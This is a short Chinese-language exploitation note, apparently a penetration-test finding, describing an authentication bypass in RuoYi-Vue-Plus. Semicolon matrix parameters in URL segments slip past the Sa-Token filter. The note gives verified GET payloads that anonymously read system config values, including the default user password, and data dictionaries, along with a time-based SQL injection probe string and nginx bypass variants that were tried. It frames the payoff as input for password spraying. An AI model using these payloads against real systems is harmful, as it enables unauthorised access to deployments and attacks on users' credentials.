RuoYi-Vue-Plus 全局鉴权过滤器（Sa-Token）的路径匹配可被 URL 段内分号矩阵参数打散：在受保护路径的中段插入 `;x` 使过滤器不匹配拦截规则，而 Spring PathPattern 会剥掉 matrix 参数正常路由到控制器。

适用条件：目标把某些控制器挂在 security excludes/白名单里（典型 `/system/config/configKey/**`、`/system/dict/data/type/**`），但 plain 路径仍被别的拦截规则拦住。

已验证 payload：
1) 任意 sys_config 键：
   GET /system/config;x/configKey/sys.user.initPassword
   -> plain GET /system/config/configKey/sys.user.initPassword 返回 {"code":401,"msg":"认证失败，无法访问系统资源"}
   -> 变体返回 {"code":200,"msg":"123456"}  (值在 msg 字段)
2) 任意数据字典：
   GET /system/dict/data;x/type/sys_yes_no
   -> {"code":200,"data":[{"dictLabel":"是","dictValue":"Y"},...]}

边界：
- 只对白名单端点生效；/system/user;x/list、/system/user;x/1、/system/config;x/list 仍 401。
- {configKey} 是参数化查询，' AND (SELECT 1 FROM (SELECT SLEEP(3))x)-- - 无延迟（0.51s）。
- 同族 .js 后缀绕过会污染末段路径变量（/system/user/list.js 被当 {userId}="list.js" 报 Long 类型错），且 `;.js` 组合不被静态白名单接受（401）。
- nginx 前置对 /actuator、/v3/api-docs、/druid 直接 403，`;`/%2f/..;/ 等 8 变体不可绕。

价值：匿名读取全部 sys_config 与业务字典（初始口令、注册开关、上传/OSS 展示策略等），常可直接用于后续口令喷洒与配置理解。